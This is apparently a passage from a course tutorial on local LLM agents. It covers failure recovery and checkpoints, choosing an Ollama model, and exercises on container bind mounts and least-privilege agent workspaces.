- **The gauntlet.**  Before declaring success, try to falsify it: requirements, correctness, edge cases, tool misuse, regression, security, fake completeness, complexity, evidence.
- **Recovery depends on the failure.**

| What you observe | What to do |
|---|---|
| Input overflow or truncated input | Reconcile limits, compact once, then start fresh from the checkpoint |
| Output limit or incomplete tool call | Inspect what executed and which files changed, then split and re-verify |
| Tool output truncated | Narrow the query or read specific ranges |
| Connection lost or crash | Treat the in-flight effect as `UNKNOWN` and verify before replay |
| Compaction failed | Keep the checkpoint and old session records; rebuild from the checkpoint |

Never concatenate partial JSON into something you treat as complete, and never retry an unchanged failing payload.  Compact at a natural boundary, just after a commit and a checkpoint, then re-anchor: read `RESUME.md`, run `git status` and `git log --oneline -5`, and re-read any file before editing.  Where the summary and the disk disagree, the disk wins.

> Compaction is not a substitute for the checkpoint.  A summary is generated by the same model whose context is in trouble; the checkpoint was written deliberately, while things were going well.
{: .tb-pitfall data-title="Common Misconception"}

### Which model to point at it

| Model | Pull | Roughly | When to reach for it |
|---|---|---|---|
| `llama3.2` | already pulled | 2 GB | The default.  Learn what the ceiling feels like |
| `llama3.2:1b` | `ollama pull llama3.2:1b` | 1.3 GB | Deliberately too small, for seeing a failure mode |
| `qwen2.5:7b` | `ollama pull qwen2.5:7b` | 4.7 GB | 16 GB machines; steadier at a long protocol |
| `hermes3:8b` | `ollama pull hermes3:8b` | 4.7 GB | When structured output and tool calls keep breaking |
| `qwen3.8:27b` | `ollama pull qwen3.8:27b` | 18 GB | 24 GB or more; a reasoning model for long-horizon work |
{: .tb-full}

The advertised maximum is not your server's allocation.  `PI_REASONING=auto` turns reasoning on only for a model that advertises a `thinking` capability; do not force `PI_REASONING=on` for a model you have not confirmed supports it.

### Reading the skill as a skill

The skill routes: `SKILL.md` loads one reference per phase, because guidance that does not fit is not followed.  Its description is the trigger, and it states its own limits: a skill cannot restart a dead process, enforce model compliance, or establish the outcome of a mutation whose response was lost.

### Questions to Work Through

{:start="10"}
10.  The skill writes a checkpoint marked `UNKNOWN` *before* a mutation.  Construct a scenario where recording only after the fact causes real damage, and say what the `UNKNOWN` checkpoint lets the next session do.
11.  An agent produced a passing test suite for code that is plainly wrong.  Using the evidence hierarchy, explain how both can be true, and name the two kinds of evidence that would have caught it.

---

## Exercises

Optional and ungraded, so you can lay out the mounts and permissions yourself.

1.  **Build a safe agent workspace.**  Write the `mkdir`, `chmod`, and `docker run` commands for a three-agent pipeline (Researcher, Writer, Critic), each with its own identity directory.  Researcher writes its workspace; Writer reads Researcher's workspace read-only and writes its own; Critic reads Writer's workspace read-only and writes to a shared `/output`.  No agent may read another's `config/` or `logs/`.

   *You've succeeded when* you can point to the `-v` flag that enforces each rule.

2.  **Blast radius.**  Rank these from safest to most dangerous: (a) root with `-v /:/host`; (b) non-root with write access only to `/workspace/output`; (c) `--read-only` with one tmpfs at `/tmp`.

   *You've succeeded when* you can say what is protected and what is still at risk in one sentence each.

---

## Reflection Prompt

*Personal:* Least privilege says a process gets exactly the access it needs.  Think of a role where you had more access, information, or authority than you needed.  Did that excess create risks you were aware of?

*Technical:* When would a developer in a hurry mount the whole home directory instead of one workspace?  What pressure causes that, and what safe-by-default tool would make the restrictive option easier?

*Societal:* What is the equivalent of identity directories in a multi-tenant cloud, and who enforces it: provider, developer, or user?

---

## Where This Goes Next

Identity directories and bind mounts are filesystem-level controls.  The next activity zooms out to the container: what Docker's namespace and cgroup isolation guarantees, and what it leaves unprotected, when the process inside is an agent that can run code.

---

## Further Reading

- OWASP, "The Principle of Least Privilege."  https://web.archive.org/web/20241205123959/https://owasp.org/www-project-developer-guide/draft/design/web_app_checklist/digital_identity/
- Docker Documentation, "Use volumes."  https://docs.docker.com/storage/volumes/
- pi.  https://pi.dev
- pi-openai-compat.  https://github.com/BillJr99/pi-openai-compat
- Docker Documentation, "Networking."  https://docs.docker.com/engine/network/
- Julia Evans, "How containers work: overlayfs."  https://jvns.ca/blog/2019/11/18/how-containers-work--overlayfs/
- Saltzer and Schroeder, "The Protection of Information in Computer Systems."  *Proceedings of the IEEE* (1975).

## Terminal Walkthrough

Watch the container read and write the mounted directory while a file outside it stays on the host.

[Watch: Watch a one-folder isolation check]({{ site.baseurl }}/viz/?mode=terminal#cs357-tut-containerisolation-onefolder-terminal) · [Inspect the simulator]({{ site.baseurl }}/viz/?mode=simulate#cs357-tut-containerisolation-onefolder-terminal)
